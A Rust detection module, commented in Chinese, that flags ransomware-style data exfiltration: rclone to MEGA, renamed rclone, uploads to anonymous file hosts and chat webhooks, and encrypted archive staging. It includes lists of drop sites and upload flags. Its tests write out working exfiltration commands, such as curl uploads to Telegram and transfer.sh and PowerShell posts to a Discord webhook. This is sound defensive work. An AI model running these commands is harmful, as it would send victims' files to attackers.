//! 数据外泄（双重勒索「先偷后锁」，对标 Elastic / Sigma 的 rclone 外传、匿名网盘上传规则）/ Data exfiltration
//!
//! LockBit、BlackCat 等团伙加密前先把数据偷走，用于二次勒索：
//! - rclone 往 MEGA 等网盘传：严重；改了名的 rclone（按它独有的参数认出来）：严重；
//!   带勒索团伙惯用参数（关证书校验、多线程、按时间筛选）批量拷贝：高危。开发者平常用 rclone 同步不报；
//! - 用 curl / PowerShell 把文件传到匿名网盘、Telegram 机器人、Discord Webhook：高危（窃密木马的标准出口）；
//! - 打带密码且加密文件列表的压缩包（rar -hp、7z -mhe=on）：高危，只加密码：中危；
//! - WinSCP 脚本化上传：中危。

use crate::domain::Severity;

use super::hit::{hit, Hit};

/// rclone 独有的参数：改名后靠它认出来
const RCLONE_FLAGS: &[&str] = &[
    "--transfers", "--multi-thread-streams", "--ignore-existing", "--no-check-certificate", "--max-age", "--min-age",
    "--bwlimit", "--checkers", "--auto-confirm", "--include-from", "--exclude-from", "--fast-list",
];
/// 勒索团伙外传时常用的那一组
const RCLONE_GANG_FLAGS: &[&str] = &["--no-check-certificate", "--max-age", "--multi-thread-streams", "--ignore-existing", "--auto-confirm"];

/// 匿名网盘与即时通讯出口
const DROP_SITES: &[&str] = &[
    "transfer.sh", "file.io", "temp.sh", "0x0.st", "bashupload.com", "oshi.at", "gofile.io", "anonfiles", "catbox.moe",
    "litterbox.catbox", "webhook.site", "discord.com/api/webhooks", "discordapp.com/api/webhooks", "api.telegram.org/bot",
    "pastebin.com/api", "ufile.io", "filebin.net", "pixeldrain.com/api", "tmpfiles.org",
];
/// 命令里表示「上传文件」的写法
const UPLOAD_MARKERS: &[&str] = &[
    " -t ", "--upload-file", "-f file=@", "-f \"file=@", "-f 'file=@", "-f document=@", "-f \"document=@", "--data-binary @", "-d @",
    "-infile", "-method put", "-method post", "uploadfile(", "senddocument", "-form @{",
];

/// 判定命令行（已转小写）；`name` 为进程名
pub fn check(cmd_l: &str, name: &str) -> Option<Hit> {
    let has = |s: &str| cmd_l.contains(s);
    let count = |xs: &[&str]| xs.iter().filter(|x| cmd_l.contains(*x)).count();
    let name = name.to_ascii_lowercase();

    // ---- rclone
    let verb = [" copy ", " sync ", " move ", " copyto "].iter().any(|v| cmd_l.contains(v));
    let is_rclone = name.starts_with("rclone");
    if verb && (is_rclone || has("rclone")) && (has("mega:") || has("mega.nz") || has(" mega ")) {
        return hit(Severity::Critical, "rclone 正把文件传往 MEGA 网盘（勒索团伙外传数据的惯用组合）", &["T1567.002"]);
    }
    if verb && !is_rclone && !has("rclone") && count(RCLONE_FLAGS) >= 2 {
        return hit(Severity::Critical, "改名的 rclone 正在批量外传文件", &["T1567.002", "T1036.003"]);
    }
    if verb && (is_rclone || has("rclone")) && count(RCLONE_GANG_FLAGS) >= 2 {
        return hit(Severity::High, "rclone 带勒索团伙惯用参数批量拷贝文件", &["T1567.002"]);
    }

    // ---- MEGAcmd
    if has("mega-put") || (has("megacmd") && has(" put ")) {
        return hit(Severity::High, "用 MEGAcmd 往 MEGA 网盘上传文件", &["T1567.002"]);
    }

    // ---- 匿名网盘 / Webhook
    let uploader = ["curl", "wget", "powershell", "pwsh", "invoke-webrequest", "invoke-restmethod", "iwr ", "irm "].iter().any(|t| cmd_l.contains(t));
    if uploader && DROP_SITES.iter().any(|d| cmd_l.contains(d)) && UPLOAD_MARKERS.iter().any(|m| cmd_l.contains(m)) {
        return hit(Severity::High, "把文件上传到匿名网盘 / 聊天机器人（窃密木马的常见出口）", &["T1567", "T1041"]);
    }

    // ---- 加密打包
    let packer = ["rar", "winrar", "7z", "7za", "7zr", "7zz"].iter().any(|p| name == *p || name == format!("{p}.exe") || cmd_l.starts_with(&format!("{p} ")) || cmd_l.contains(&format!("\\{p}.exe")) || cmd_l.contains(&format!("/{p} ")));
    let adding = has(" a ") || cmd_l.ends_with(" a");
    if packer && adding {
        if has(" -hp") || has("-mhe=on") {
            return hit(Severity::High, "打包加密压缩包并隐藏文件列表（外传前的数据整理）", &["T1560.001"]);
        }
        if has(" -p") {
            return hit(Severity::Medium, "打包带密码的压缩包", &["T1560.001"]);
        }
    }

    // ---- WinSCP 脚本上传
    if (name.starts_with("winscp") || has("winscp")) && (has("/command") || has("/script")) && has("put ") {
        return hit(Severity::Medium, "WinSCP 脚本化上传文件", &["T1048"]);
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    fn sev(cmd: &str, name: &str) -> Option<Severity> {
        check(&cmd.to_ascii_lowercase(), name).map(|h| h.severity)
    }

    #[test]
    fn rclone_exfiltration() {
        assert_eq!(sev(r"rclone.exe copy C:\Finance mega:backup -q --ignore-existing --auto-confirm --multi-thread-streams 12 --transfers 12", "rclone.exe"), Some(Severity::Critical));
        // 改名为 svchost 的 rclone
        assert_eq!(sev(r"C:\ProgramData\svchost.exe copy \\fs01\share remote:dump --transfers 32 --no-check-certificate", "svchost.exe"), Some(Severity::Critical));
        assert_eq!(sev("rclone copy /Users/a/Documents s3x:stash --no-check-certificate --max-age 1y", "rclone"), Some(Severity::High));
        // 开发者日常同步：不报
        assert_eq!(sev("rclone sync ./site gdrive:site --progress", "rclone"), None);
        assert_eq!(sev("rclone config", "rclone"), None);
    }

    #[test]
    fn drop_sites_and_webhooks() {
        assert_eq!(sev("curl -F document=@/tmp/l.zip https://api.telegram.org/bot123:abc/sendDocument?chat_id=1", "curl"), Some(Severity::High));
        assert_eq!(sev("curl --upload-file ./db.zip https://transfer.sh/db.zip", "curl"), Some(Severity::High));
        assert_eq!(sev(r#"powershell Invoke-RestMethod -Uri https://discord.com/api/webhooks/1/x -Method Post -InFile c:\u\p.zip"#, "powershell.exe"), Some(Severity::High));
        // 只是下载 / 打开网页：不报
        assert_eq!(sev("curl -fsSL https://transfer.sh/abc/tool.sh -o tool.sh", "curl"), None);
        assert_eq!(sev("curl -T backup.tar https://nas.local/upload", "curl"), None);
    }

    #[test]
    fn encrypted_staging_archives() {
        assert_eq!(sev(r"rar.exe a -hpSecret -r C:\temp\out.rar C:\Users\a\Documents", "rar.exe"), Some(Severity::High));
        assert_eq!(sev(r#""C:\Program Files\7-Zip\7z.exe" a -pX -mhe=on d.7z D:\HR"#, "7z.exe"), Some(Severity::High));
        assert_eq!(sev("7z a -pinfected sample.7z sample.bin", "7z"), Some(Severity::Medium));
        assert_eq!(sev("7z x archive.7z -p123", "7z"), None, "解压不算");
        assert_eq!(sev("7z a release.7z dist/", "7z"), None, "不加密的打包不算");
    }

    #[test]
    fn winscp_and_megacmd() {
        assert_eq!(sev(r#"winscp.com /command "open sftp://u@1.2.3.4" "put C:\data\*" "exit""#, "winscp.com"), Some(Severity::Medium));
        assert_eq!(sev("mega-put /Users/a/Documents /Root/stash", "mega-put"), Some(Severity::High));
    }
}
